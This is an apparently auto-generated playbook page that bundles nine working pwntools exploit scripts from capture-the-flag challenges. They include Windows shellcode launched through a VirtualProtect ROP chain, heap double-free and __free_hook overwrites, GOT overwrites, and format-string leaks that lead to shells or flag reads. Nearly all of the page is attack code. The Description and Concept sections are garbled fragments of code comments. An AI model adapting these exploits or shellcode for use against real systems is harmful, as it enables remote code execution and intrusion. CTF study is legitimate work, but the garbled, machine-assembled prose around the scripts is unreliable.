# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-36ABB03EF641E6B8`
> Repository: nobodyisnobody/write-ups
> Original path: INTENT.CTF.2022/pwn/PwnME/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/INTENT.CTF.2022/pwn/PwnME/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** INTENT.CTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 get .bss copy zone

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 get .bss copy zone

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

pwntools, strings, python, gdb

## Phases

### analysis: Review the documented script

shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
from pwn import *
context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

shellc=asm('''
and rsp,0xfffffffffffffff0
/* Get kernel32.dll base address */
xor rdi, rdi            /* RDI = 0x0 */
mul rdi                 /* RAX&RDX =0x0 */
mov rbx, gs:[rax+0x60]  /* RBX = Address_of_PEB */
mov rbx, [rbx+0x18]     /* RBX = Address_of_LDR */
mov rbx, [rbx+0x20]     /* RBX = 1st entry in InitOrderModuleList / ntdll.dll  */
mov rbx, [rbx]          /* RBX = 2nd entry in InitOrderModuleList / kernelbase.dll */
mov rbx, [rbx]          /* RBX = 3rd entry in InitOrderModuleList / kernel32.dll */
mov rbx, [rbx+0x20]     /* RBX = &kernel32.dll ( Base Address of kernel32.dll) */
mov r8, rbx             /* RBX & R8 = &kernel32.dll */

/* Get kernel32.dll ExportTable Address */
mov ebx, [rbx+0x3C]     /* RBX = Offset NewEXEHeader */
add rbx, r8             /* RBX = &kernel32.dll + Offset NewEXEHeader = &NewEXEHeader */
xor rcx, rcx            /* Avoid null bytes from mov edx,[rbx+0x88] by using rcx register to add */
add cx, 0x88ff
shr rcx, 0x8            /* RCX = 0x88ff --> 0x88 */
mov edx, [rbx+rcx]      /* EDX = [&NewEXEHeader + Offset RVA ExportTable] = RVA ExportTable  */
add rdx, r8             /* RDX = &kernel32.dll + RVA ExportTable = &ExportTable  */

/* Get &AddressTable from Kernel32.dll ExportTable */
xor r10, r10
mov r10d, [rdx+0x1C]    /* RDI = RVA AddressTable */
add r10, r8             /* R10 = &AddressTable */

/* Get &NamePointerTable from Kernel32.dll ExportTable */
xor r11, r11
mov r11d, [rdx+0x20]    /* R11 = [&ExportTable + Offset RVA Name PointerTable] = RVA NamePointerTable */
add r11, r8             /* R11 = &NamePointerTable (Memory Address of Kernel32.dll Export NamePointerTable) */

/* Get &OrdinalTable from Kernel32.dll ExportTable */
xor r12, r12
mov r12d, [rdx+0x24]    /* R12 = RVA  OrdinalTable */
add r12, r8             /* R12 = &OrdinalTable */

jmp short apis

/* Get the address of the API from the Kernel32.dll ExportTable */
getapiaddr:
pop rbx                 /* save the return address for ret 2 caller after API address is found */
pop rcx                 /* Get the string length counter from stack */
xor rax, rax            /* Setup Counter for resolving the API Address after finding the name string */
mov rdx, rsp            /* RDX = Address of API Name String to match on the Stack */
push rcx                /* push the string length counter to stack */
loop:
mov rcx, [rsp]          /* reset the string length counter from the stack */
xor rdi,rdi             /* Clear RDI for setting up string name retrieval */
mov edi, [r11+rax*4]    /* EDI = RVA NameString = [&NamePointerTable + (Counter * 4)] */
add rdi, r8             /* RDI = &NameString    = RVA NameString + &kernel32.dll */
mov rsi, rdx            /* RSI = Address of API Name String to match on the Stack  (reset to start of string) */
repe cmpsb              /* Compare strings at RDI & RSI */
je resolveaddr          /* If match then we found the API string. Now we need to find the Address of the API  */
incloop:
inc rax
jmp short loop

/* Find the address of GetProcAddress by using the last value of the Counter */
resolveaddr:
pop rcx                 /* remove string length counter from top of stack */
mov ax, [r12+rax*2]     /* RAX = [&OrdinalTable + (Counter*2)] = ordinalNumber of kernel32. */
mov eax, [r10+rax*4]    /* RAX = RVA API = [&AddressTable + API OrdinalNumber] */
add rax, r8             /* RAX = Kernel32. = RVA kernel32. + kernel32.dll BaseAddress */
push rbx                /* place the return address from the api string call back on the top of the stack */
ret                     /* return to API caller */

apis:
/* WinExec | String length : 7 */
xor rcx, rcx
add cl, 0x7                 /* String length for compare string */
mov rax, 0x9C9A87BA9196A80F /* not 0x9C9A87BA9196A80F = 0xF0,WinExec  */
not rax				/* mov rax, 0x636578456e6957F0 // cexEniW,0xF0 : 636578456e6957F0 - Did Not to avoid WinExec returning from strings static analysis */
shr rax, 0x8                /* xEcoll,0xFFFF --> 0x0000,xEcoll */
push rax
push rcx                    /* push the string length counter to stack */
call getapiaddr             /* Get the address of the API from Kernel32.dll ExportTable */
mov r14, rax                /* R14 = Kernel32.WinExec Address */

/*  WinExec:  LPCSTR lpCmdLine,    => RCX = "cmd.exe",0x0 */
/*   UINT   uCmdShow      => RDX = 0x1 = SW_SHOWNORMAL */

xor rcx, rcx
mul rcx                     /* RAX & RDX & RCX = 0x0 */
/* calc.exe | String length : 8 */
push rax                    /* Null terminate string on stack */
lea rcx,command[rip]
inc rdx                     /* RDX = 0x1 = SW_SHOWNORMAL */
sub rsp, 0x20               /* WinExec clobbers first 0x20 bytes of stack (Overwrites our command string when proxied to CreatProcessA) */
call r14                    /* Call WinExec("cmd.exe", SW_HIDE) */

command:
	.string "cmd.exe"
''')

if args.REMOTE:
 p = remote('{target_ip}', 8888)
else:
 p = remote('127.0.0.1', 8888)

gadgets = int(rcu('gadgets: ', '\n'),16)
logleak('gadgets', gadgets)

rsp = int(rcu('RSP : ', '\n'),16)
logleak('RSP', rsp)

pop_rcx = gadgets+5
pop_rdx = gadgets+10
pop_r8 = gadgets+15
pop_r9 = gadgets+20
call_rsp = gadgets

virtualprotect = int(rcu('VirtualProtect: ', '\n'),16)
logleak('VirtualProtect', virtualprotect)

payload = b'A'*4096+p64(0xcafee3e0)+p64(0xdeadbeef)*3
zone = (rsp-0x1100) & 0xfffffffffffff000
# simple ROP that make stack executable by calling VirtualProtect, then jump to our shellcode
payload += p64(pop_rcx)+p64(zone)
payload += p64(pop_rdx)+p64(0x2000)
payload += p64(pop_r8)+p64(0x40)
payload += p64(pop_r9)+p64(rsp)
payload += p64(virtualprotect)
payload += p64((rsp-0x11d0)+0x158)
payload += b'\x90'*48
payload += shellc

p.send(p32(len(payload)))
p.send(payload)

context.log_level = 'debug'

sla('Windows>', 'more C:\\Users\\Administrator\\Desktop\\flag.txt')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("redact_patched")
libc = ELF("./libc-2.31.so")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "lac.tf", "31281"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

gadget_add = 0x00000000004011e8 # add dword ptr [rbp - 0x3d], ebx ; nop dword ptr [rax + rax] ; ret
gadget_pops = 0x0000000000401610 # pop rbx ; pop r12 ; pop rbp ; ret
pop_rdi = 0x000000000040177b # pop rdi ; ret

def add_gadget(address, val):
  global gadget_add
  global gadget_pops
  return p64(gadget_pops)+p64(val & 0xffffffff)+p64(0)+p64(address+0x3d)+p64(gadget_add)

bss = 0x404c00
# overwrite _ZNSt8ios_base4InitC1Ev  got entry, and change it to system with_add gadget,  write 'sh' string in .bss with add_gadget, then jump to _ZNSt8ios_base4InitC1Ev@plt
payload = add_gadget(bss, u32(b'sh\x00\x00') )+add_gadget(0x404078, 0xffffffffffda1be0 ) + p64(pop_rdi)+p64(bss)+p64(0x4010f0) 
sla('text: ', 'aa')
sla('placeholder: ', payload)
sla('redact: ', '72')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("heapchall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "{target_ip}", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def alloc(idx,size):
  sla('Option: ', '1')
  sla('Slot: ', str(idx))
  sla('Size: ', str(size))

def edit(idx,data):
  sla('Option: ', '2')
  sla('Slot: ', str(idx))
  sla('content: ', data)

def free(idx):
  sla('Option: ', '3')
  sla('Slot: ', str(idx))

def view(idx):
  sla('Option: ', '4')
  sla('Slot: ', str(idx))

alloc(0,0x500)
alloc(1,0x50)
free(0)
view(0)
libc.address = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00')) - 0x219ce0
logbase()

for i in range(10):
  alloc(i,0x10)

for i in range(7):
  free(i)

view(0)
heap = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00'))
logleak('heap',heap)

# double free in fastbins
free(8)
free(9)
free(8)

for i in range(7):
  alloc(0,0x10)

alloc(1,0x10)
edit(1,p64((libc.address+0x219090)^heap))
alloc(2,0x10)
edit(2,'/bin/sh\x00')
alloc(3,0x10)
alloc(4,0x10)
edit(4,p64(libc.sym['system'])*2)
view(2)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("tickets_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "{target_ip}", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def add(type,data):
  sla('Option: ', '1')
  sla('type: ', str(type))
  sla('limit): ', data)

def edit(idx,data):
  sla('Option: ', '2')
  sla('no: ', str(idx))
  sla('limit): ', data)

def show():
  sla('Option: ', '3')

add(2,'a')
add(2,'b')
# overwrite function entry on heap
edit(0,'A'*40+p64(0x402d98))

edit(1,'c')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("alphabet.bin_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "alphabet.challenges.ctf.ritsec.club", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def checksum(data):
  sum = 0
  for c in data:
    sum += ord(c) ^ 0x55
    sum &= 0xff
  return sum

def write(dst, src):
  global stack
  payload = b'Z'+p8(8)+p64(0x10000000000000000-((stack-src)+18))+p64(0x10000000000000000-((stack-dst)+18))+p64(0xdeadbeef)
  payload += p8(checksum(payload))
  sla('threads\n', payload)

def writeval(dst, val):
  temp = 0x404800
  pos = 0
  for c in val:
    addr = next(libc.search(c))
    write(temp+pos, addr)
    pos += 1
  write(dst, temp)

payload = b'Z'+p8(8)+p64(0x10000000000000000-((29*8)+18))+p64(0)
payload += p8(checksum(payload))
sla('threads\n', payload)
libc.address = u64(rcu('characters: ', '\n').ljust(8,b'\x00'))-0x8cf43
logbase()

payload = b'Z'+p8(8)+p64(0x10000000000000000-((2*8)+18))+p64(0)
payload += p8(checksum(payload))
sla('threads\n', payload)
stack = u64(rcu('characters: ', '\n').ljust(8,b'\x00'))
logleak('stack', stack)

writeval(exe.got['fgets'], p64(libc.sym['gets']))

rop = ROP(libc)
# gadgets
syscall = libc.address+0x0000000000091396 # syscall; ret;
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
pop_rdx = libc.address+0x000000000011f497 # pop rdx ; pop r12 ; ret
pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]
# open/read/write ROP
payload2= b'A'*0x30
payload2 += b'flag.txt\x00'.ljust(0x18,b'\x00')
payload2 += p64(pop_rdi)+p64(stack+0x30)+p64(pop_rsi)+p64(0)+p64(pop_rax)+p64(2)+p64(syscall)
payload2 += p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(0x404900)+p64(pop_rdx)+p64(0x100)*2+p64(pop_rax)+p64(0)+p64(syscall)
payload2 += p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(0x404900)+p64(pop_rdx)+p64(0x100)*2+p64(pop_rax)+p64(1)+p64(syscall)

p.sendline(payload2)

gadget = libc.address+0x0000000000114efc # add rsp, 0x68 ; ret
if args.GDB:
  print('put breakpoint here gadget='+hex(gadget))
  pause()
writeval(stack-0x28, p64(gadget))
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("uaf_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "host1.metaproblems.com", "5600"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def create(rules):
  sla('> ', '1')
  sa('\n', rules)

def show(idx):
  sla('> ', '2')
  sla('\n', str(idx))

def edit(idx,rules):
  sla('> ', '3')
  sla(':\n', str(idx))
  sa('\n', rules)

def free(idx):
  sla('> ', '4')
  sla(':\n', str(idx))

for i in range(10):
  create('A')

for i in range(8):
  free(7-i)

show(0)
libc.address = u64(rcu(': ', '\n').ljust(8,b'\x00'))-0x3ebca0
logbase()

create('B')
edit(2,p64(libc.sym['__free_hook']))
create('/bin/sh\x00')
create(p64(libc.sym['system']))
free(1)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("EldenRIIngLite_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "sunshinectf.games", "22003"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

sla(': ','aaaa')
sla(': ','bbbb')
sla(': ','2')
sla(': ','3')
sla(': ','y')
sla(': ','cccc')

sla(': ','1')
payload = 'a'*16+p64(exe.got['puts'])
sa(': ', payload)
sla(': ','3')
leak = int(rcu('dropped ', ' '),10)
logleak('put address', leak)
libc.address = leak - libc.sym['puts']
logbase()

sla(': ','2')
sla(': ','3')
sla(': ','y')
# overwrite first chunk address with __free_hook-8
payload = p64(1)+p64(0x0001000000000000)+p64(0)*14+p64(libc.sym['__free_hook']-8)+p64(0)*6+p64(libc.sym['__free_hook']-8)
sa(': ', payload)

sla(': ','2')
sla(': ','3')
sla(': ','y')
# system('/bin/sh')  when free
sa(': ', b'/bin/sh\x00'+p64(libc.sym['system']))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("task_patched")
libc = ELF("./libc-2.27.so")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "0.cloud.chals.io","33744"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# leak canary, exe & libc addresses
sla('message: ', '.%15$p..%17$p..%19$p.')
# got our leaks
canary = int(rcu('.','.'),16)
logleak('canary', canary)
exe.address = int(rcu('.','.'),16)-0xc63
logleak('prog base', exe.address)
libc.address = int(rcu('.','.'),16)-0x21c87
logbase()

# our rop
rop = ROP(libc)
buff = exe.bss(0xa00)
rop.call('gets', [buff])
rop.call('open', [buff,0])
rop.call('read', [3, buff,128])
rop.call('write', [1, buff,128])

payload = b'x'*0x48+p64(canary)+p64(0xdeadbeef)+ rop.chain()
sla('message: ', payload)

p.clean()
# flag filename 
sl('/flag.txt\x00')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 get .bss copy zone

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("app_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host , port = "{target_ip}", "10002"
p = remote(host,port)

# get .bss copy zone
leak1 = int(rcu('Saved : ', '\n'),16)
logleak('leak1', leak1)

# brute force real .bss address & eventually calculate prog base with it (not really needed)
q = process('./rev2 '+hex(leak1>>12), shell=True)
q.recvuntil('= ', drop=True)
exe.address = int(q.recvuntil('\n'),16) - 0x4000
q.close()
logleak('prog base', exe.address)

# leak libc copy zone
leak2 = int(rcu('Saved : ', '\n'),16)
q = process('./rev3 '+hex(leak2>>12), shell=True)
q.recvuntil('= ', drop=True)
libc.address = int(q.recvuntil('\n'),16) + 0x3000
q.close()
logbase()

# bruteforce crc32 for a zone before the .bss copy zone
count = 0x1000
while (True):
  q = process('./rev2b '+hex((leak1-count)>>12), shell=True)
  try:
    q.recvuntil('found = ', drop=True)
    crc = int(q.recvuntil('\n'),16)
    q.close()
    break
  except:
    q.close()
    count += 0x1000

print('crc = '+hex(crc))

# try to allocate a zone just before .bss copy zone, with a size that contains it
sla('> ', '2')
sa('> ', p64(crc))
sla('> ', str(count+0x3000))

leak3 = int(rcu('Your Map: ', '\n'),16)
logleak("offset", leak1-leak3)

# write in the .bss copy zone, the strlen .got entry with system() address
sla('> ', '4')
sla('> ', str((leak1-leak3)+0x30))
p.write(p64(libc.sym['system']))

# load memoy (copy back w zones in the program)
sla('> ', '1')
# execute /bin/sh via strlen(buff)
sla('> ', '2')
sa('> ', '/bin/sh\x00')
sla('> ', "1")

p.sendline('id;cat flag*;echo done')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `INTENT.CTF.2022/pwn/PwnME/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/INTENT.CTF.2022/pwn/PwnME/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/LA.CTF.2023/pwn/redact/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/NiteCTF.2022/pwn/Elementary-tcache/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/NiteCTF.2022/pwn/Ticket.System/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RITSEC.CTF.2023/pwn/Alphabet/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RITSEC.CTF.2023/pwn/User.Application.Firewall/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/SunshineCTF.2022/pwn/EldenRIIngLite/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TyphoonCon.CTF.2023/pwn/Echo.Time/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/WACON.CTF.2023/pwn/flash-memory/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
